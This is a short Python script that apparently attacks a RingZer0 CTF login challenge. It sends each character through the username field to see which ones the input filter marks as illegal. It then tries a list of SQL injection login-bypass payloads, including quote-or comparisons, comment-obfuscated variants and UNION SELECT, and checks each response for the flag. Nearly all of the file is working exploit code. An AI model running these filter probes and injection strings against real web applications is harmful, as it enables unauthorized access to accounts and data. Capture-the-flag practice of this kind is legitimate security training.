#!/usr/bin/env python3
import re
import string
import sys

import requests


BASE = "http://challenges.ringzer0ctf.com:10003/"
NONCE = sys.argv[1] if len(sys.argv) > 1 else "codex-filter"


def text(html):
    return re.sub(r"\s+", " ", re.sub(r"(?is)<[^>]+>", " ", html)).strip()


def classify(value):
    r = requests.post(BASE, data={"username": value, "password": "x"}, timeout=10)
    t = text(r.text)
    if "Illegal characters" in t:
        return "illegal"
    if "Wrong username" in t:
        return "wrong"
    if "FLAG-" in r.text:
        return "flag"
    return t


def main():
    chars = string.ascii_letters + string.digits + " '\"=<>-#/*()_+.%09\t\n\r"
    print(f"NONCE={NONCE}")
    for ch in chars:
        label = ch.encode("unicode_escape").decode()
        print(f"CHAR {label!r} -> {classify('a' + ch + 'b')}")
    tests = [
        "' or 2>1 /*",
        "' or 2>1 or 'a",
        "'or'2'>'1",
        "'or 2>1/*",
        "'/**/or/**/2>1/**/",
        "'||2>1/*",
        "admin' or 2>1 /*",
        "admin'or'2'>'1",
        "admin'/**/or/**/2>1/**/",
        "' UNION SELECT 1 /*",
        "' union select 1 /*",
    ]
    for q in tests:
        print(f"TEST {q!r} -> {classify(q)}")


if __name__ == "__main__":
    main()
